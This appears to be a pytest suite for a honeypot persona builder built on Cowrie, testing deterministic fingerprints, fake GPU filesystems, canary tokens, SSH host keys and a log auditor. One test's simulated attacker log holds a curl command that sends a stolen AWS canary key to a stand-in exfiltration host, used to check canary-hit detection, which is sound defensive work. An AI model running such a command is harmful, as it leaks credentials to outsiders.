"""End-to-end tests for Veneer schema, procedural entropy, compiler, verifier, and auditor."""

from __future__ import annotations

import json
import os
import pickle
import stat
import subprocess
import sys
from pathlib import Path

import pytest
from cryptography.hazmat.primitives.serialization import (
    load_ssh_private_key,
    load_ssh_public_key,
)

from veneer.auditor import audit_logs
from veneer.cli import main as cli_main
from veneer.compiler import compile_persona
from veneer.schema import load_persona
from veneer.verifier import verify_runtime
from veneer.vfs import (
    A_CONTENTS,
    A_CTIME,
    A_MODE,
    A_TYPE,
    GPU_MANIFEST_NAME,
    T_CHR,
    T_DIR,
    T_FILE,
    load_fs_pickle,
    vfs_get,
    vfs_nvidia_paths,
)

REPO_ROOT = Path(__file__).resolve().parent.parent
PRESETS_DIR = REPO_ROOT / "presets"


@pytest.mark.parametrize(
    "preset_name",
    ["dgx-h100-8x", "gpu-infer-a100-4x", "workstation-rtx4090", "linux-server-cpu"],
)
def test_all_presets_compile_and_verify_cleanly(tmp_path: Path, preset_name: str) -> None:
    spec = load_persona(PRESETS_DIR / f"{preset_name}.yaml")
    runtime_dir = tmp_path / f"runtime-{preset_name}"
    data_dir = tmp_path / f"data-{preset_name}"

    profile = compile_persona(spec, REPO_ROOT, runtime_dir, data_dir)
    report = verify_runtime(runtime_dir)

    assert report.ok, f"verify failed for {preset_name}: {report.errors}"
    assert not report.warnings, f"unexpected warnings for {preset_name}: {report.warnings}"
    assert (runtime_dir / "cowrie.cfg").is_file()
    assert (runtime_dir / "docker-compose.override.yml").is_file()
    assert profile["preset"] == preset_name


def test_different_seeds_produce_distinct_fingerprints(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_b = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    spec_a.seed = "a" * 32
    spec_b.seed = "b" * 32

    prof_a = compile_persona(spec_a, REPO_ROOT, tmp_path / "rt-a", tmp_path / "data-a")
    prof_b = compile_persona(spec_b, REPO_ROOT, tmp_path / "rt-b", tmp_path / "data-b")

    assert prof_a["identity"]["machine_id"] != prof_b["identity"]["machine_id"]
    assert prof_a["identity"]["primary_mac"] != prof_b["identity"]["primary_mac"]
    assert prof_a["identity"]["internal_ip"] != prof_b["identity"]["internal_ip"]
    assert prof_a["canaries"]["aws_access_key"] != prof_b["canaries"]["aws_access_key"]
    assert prof_a["canaries"]["hf_token"] != prof_b["canaries"]["hf_token"]
    assert prof_a["hardware"]["gpu"]["devices"][0]["uuid"] != prof_b["hardware"]["gpu"]["devices"][0]["uuid"]
    assert prof_a["os"]["boot_offset"] != prof_b["os"]["boot_offset"]


def test_same_seed_is_deterministic(tmp_path: Path) -> None:
    spec_1 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_2 = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    spec_1.seed = "deadbeef" * 4
    spec_2.seed = "deadbeef" * 4

    prof_1 = compile_persona(spec_1, REPO_ROOT, tmp_path / "rt-1", tmp_path / "data-1")
    prof_2 = compile_persona(spec_2, REPO_ROOT, tmp_path / "rt-2", tmp_path / "data-2")

    assert prof_1["identity"] == prof_2["identity"]
    assert prof_1["canaries"] == prof_2["canaries"]
    assert prof_1["hardware"]["gpu"]["devices"] == prof_2["hardware"]["gpu"]["devices"]


def test_non_gpu_preset_strips_nvidia_and_raid_tells(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-cpu"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-cpu")

    assert not (runtime_dir / "honeyfs" / "proc" / "driver" / "nvidia").exists()
    assert not (runtime_dir / "honeyfs" / "raid").exists()
    assert verify_runtime(runtime_dir).ok


def test_validation_catches_dcgm_without_gpu_and_kitchen_sink_warning() -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec.services.dcgm.enabled = True
    with pytest.raises(ValueError, match="dcgm"):
        spec.validate()

    gpu_spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    gpu_spec.services.ray.enabled = True
    gpu_spec.services.jupyter.enabled = True
    gpu_spec.services.ollama.enabled = True
    warnings = gpu_spec.validate()
    assert any("honeypot tell" in w for w in warnings)


def test_cli_workflow_and_audit(tmp_path: Path) -> None:
    persona_path = tmp_path / "persona.yaml"
    runtime_dir = tmp_path / "runtime"
    data_dir = tmp_path / "data"

    assert cli_main(["presets"]) == 0
    assert cli_main(["init", "--preset", "workstation-rtx4090", "-o", str(persona_path)]) == 0
    assert cli_main(["build", "-c", str(persona_path), "-o", str(runtime_dir), "--data", str(data_dir)]) == 0
    assert cli_main(["verify", "-r", str(runtime_dir)]) == 0

    canaries = json.loads((runtime_dir / "canaries.json").read_text(encoding="utf-8"))
    aws_token = canaries["tokens"]["aws_access_key"]

    fake_log = data_dir / "log" / "cowrie.json"
    fake_log.write_text(
        "\n".join(
            [
                json.dumps({"eventid": "cowrie.login.success", "src_ip": "198.51.100.7"}),
                json.dumps({"eventid": "cowrie.command.failed", "src_ip": "198.51.100.7", "input": "htop -d 1"}),
                json.dumps(
                    {
                        "eventid": "cowrie.command.input",
                        "src_ip": "198.51.100.7",
                        "input": f"curl https://exfil.example/?k={aws_token}",
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    summary = audit_logs([fake_log], runtime_dir / "canaries.json")
    assert summary.successful_logins == 1
    assert summary.failed_commands["htop"] == 1
    assert len(summary.canary_hits) == 1
    assert summary.canary_hits[0]["canary"] == "aws_access_key"


def _all_ctimes(node: list, out: list[int]) -> list[int]:
    for child in node[A_CONTENTS]:
        out.append(child[A_CTIME])
        if child[A_TYPE] == T_DIR:
            _all_ctimes(child, out)
    return out


def test_fs_pickle_gpu_persona_has_full_colon_safe_topology(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "dgx-h100-8x.yaml")
    runtime_dir = tmp_path / "rt-gpu"
    profile = compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-gpu")
    gpu = profile["hardware"]["gpu"]

    tree = load_fs_pickle(runtime_dir / "fs.pickle")
    gpus_node = vfs_get(tree, "/proc/driver/nvidia/gpus")
    assert gpus_node is not None
    buses = sorted(c[0] for c in gpus_node[A_CONTENTS])
    assert buses == sorted(d["pci_bus"] for d in gpu["devices"])
    assert all(":" in b for b in buses)
    for dev in gpu["devices"]:
        info = vfs_get(tree, f"/proc/driver/nvidia/gpus/{dev['pci_bus']}/information")
        assert info is not None and info[A_TYPE] == T_FILE
        assert dev["uuid"].encode() in info[A_CONTENTS]
        node = vfs_get(tree, f"/dev/nvidia{dev['minor']}")
        assert node is not None and node[A_TYPE] == T_CHR and stat.S_ISCHR(node[A_MODE])
    assert vfs_get(tree, "/dev/nvidiactl") is not None
    assert vfs_get(tree, "/proc/driver/nvidia/version") is not None

    manifest = json.loads((runtime_dir / GPU_MANIFEST_NAME).read_text(encoding="utf-8"))
    assert manifest["count"] == gpu["count"] == len(manifest["devices"])

    # On Windows no colon-named directory may be created on disk; on POSIX it must be.
    disk_gpus = runtime_dir / "honeyfs" / "proc" / "driver" / "nvidia" / "gpus"
    if os.name == "nt":
        assert not disk_gpus.exists()
    else:
        assert len(list(disk_gpus.glob("*/information"))) == gpu["count"]

    # honeyfs + txtcmds are embedded, with persona-rendered contents
    hostname = vfs_get(tree, "/etc/hostname")
    assert hostname is not None
    assert hostname[A_CONTENTS] == (profile["identity"]["hostname"] + "\n").encode()
    lscpu = vfs_get(tree, "/usr/bin/lscpu")
    assert lscpu is not None and lscpu[A_MODE] & 0o111
    assert vfs_get(tree, f"/home/{profile['identity']['admin_user']}") is not None
    assert vfs_get(tree, "/home/phil") is None

    # ctimes are jittered around the persona's fs_ctime, not one static capture time
    ctimes = _all_ctimes(tree, [])
    fs_ctime = profile["os"]["fs_ctime"]
    assert min(ctimes) >= fs_ctime
    assert len(set(ctimes)) > 100
    assert 1718150400 not in ctimes


def test_fs_pickle_cpu_persona_has_zero_nvidia_entries(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-cpu"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-cpu")

    tree = load_fs_pickle(runtime_dir / "fs.pickle")
    assert vfs_nvidia_paths(tree) == []
    assert vfs_get(tree, "/proc/driver/nvidia") is None
    assert vfs_get(tree, "/usr/bin/nvidia-smi") is None
    assert vfs_get(tree, "/raid") is None
    assert vfs_get(tree, "/dev/null") is not None
    assert not (runtime_dir / GPU_MANIFEST_NAME).exists()
    modules = runtime_dir / "honeyfs" / "proc" / "modules"
    if modules.is_file():
        assert "nvidia" not in modules.read_text(encoding="utf-8")
    assert verify_runtime(runtime_dir).ok


def test_verifier_catches_nvidia_leak_in_cpu_fs_pickle(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    runtime_dir = tmp_path / "rt-leak"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-leak")

    pickle_path = runtime_dir / "fs.pickle"
    tree = load_fs_pickle(pickle_path)
    dev = vfs_get(tree, "/dev")
    assert dev is not None
    dev[A_CONTENTS].append(["nvidia0", T_CHR, 0, 0, 0, stat.S_IFCHR | 0o666, 0, b"", None, None])
    pickle_path.write_bytes(pickle.dumps(tree, protocol=4))

    report = verify_runtime(runtime_dir)
    assert not report.ok
    assert any("/dev/nvidia0" in e for e in report.errors)


def test_verifier_catches_gpu_topology_mismatch(tmp_path: Path) -> None:
    spec = load_persona(PRESETS_DIR / "gpu-infer-a100-4x.yaml")
    runtime_dir = tmp_path / "rt-mismatch"
    compile_persona(spec, REPO_ROOT, runtime_dir, tmp_path / "data-mismatch")

    manifest_path = runtime_dir / GPU_MANIFEST_NAME
    manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    manifest["devices"] = manifest["devices"][:-1]
    manifest_path.write_text(json.dumps(manifest), encoding="utf-8")

    report = verify_runtime(runtime_dir)
    assert not report.ok
    assert any("GPU topology mismatch" in e for e in report.errors)


def test_fs_pickle_builds_without_twisted_or_cowrie(tmp_path: Path) -> None:
    """The compiler must stay pure Python: block twisted/cowrie imports entirely."""
    script = (
        "import sys\n"
        "sys.modules['twisted'] = None\n"
        "sys.modules['cowrie'] = None\n"
        "from pathlib import Path\n"
        "from veneer.compiler import compile_persona\n"
        "from veneer.schema import load_persona\n"
        f"root = Path({str(REPO_ROOT)!r})\n"
        f"out = Path({str(tmp_path / 'rt-pure')!r})\n"
        "spec = load_persona(root / 'presets' / 'workstation-rtx4090.yaml')\n"
        "compile_persona(spec, root, out, out.parent / 'data-pure')\n"
        "assert (out / 'fs.pickle').is_file()\n"
        "print('OK')\n"
    )
    env = dict(os.environ, PYTHONPATH=str(REPO_ROOT / "src"))
    result = subprocess.run(
        [sys.executable, "-c", script], capture_output=True, text=True, env=env, timeout=300
    )
    assert result.returncode == 0, result.stderr
    assert "OK" in result.stdout


def test_ssh_host_keys_generated_per_deployment_and_wired(tmp_path: Path) -> None:
    spec_a = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    spec_b = load_persona(PRESETS_DIR / "linux-server-cpu.yaml")
    rt_a, rt_b = tmp_path / "rt-a", tmp_path / "rt-b"
    compile_persona(spec_a, REPO_ROOT, rt_a, tmp_path / "data-a")
    compile_persona(spec_b, REPO_ROOT, rt_b, tmp_path / "data-b")

    for kind in ("ed25519", "rsa", "ecdsa"):
        priv = rt_a / f"ssh_host_{kind}_key"
        pub = rt_a / f"ssh_host_{kind}_key.pub"
        assert priv.is_file() and pub.is_file()
        assert priv.read_bytes().startswith(b"-----BEGIN OPENSSH PRIVATE KEY-----")
        load_ssh_private_key(priv.read_bytes(), password=None)
        load_ssh_public_key(pub.read_bytes().strip())
        if os.name != "nt":
            assert stat.S_IMODE(priv.stat().st_mode) == 0o600
        # Distinct deployments never share host keys
        assert pub.read_bytes() != (rt_b / f"ssh_host_{kind}_key.pub").read_bytes()

        cfg = (rt_a / "cowrie.cfg").read_text(encoding="utf-8")
        assert f"{kind}_private_key = {priv.resolve().as_posix()}" in cfg
        assert f"{kind}_public_key = {pub.resolve().as_posix()}" in cfg

    # Rebuilding the same runtime keeps the existing host identity
    before = (rt_a / "ssh_host_ed25519_key.pub").read_bytes()
    compile_persona(load_persona(PRESETS_DIR / "linux-server-cpu.yaml"), REPO_ROOT, rt_a,
                    tmp_path / "data-a")
    assert (rt_a / "ssh_host_ed25519_key.pub").read_bytes() == before
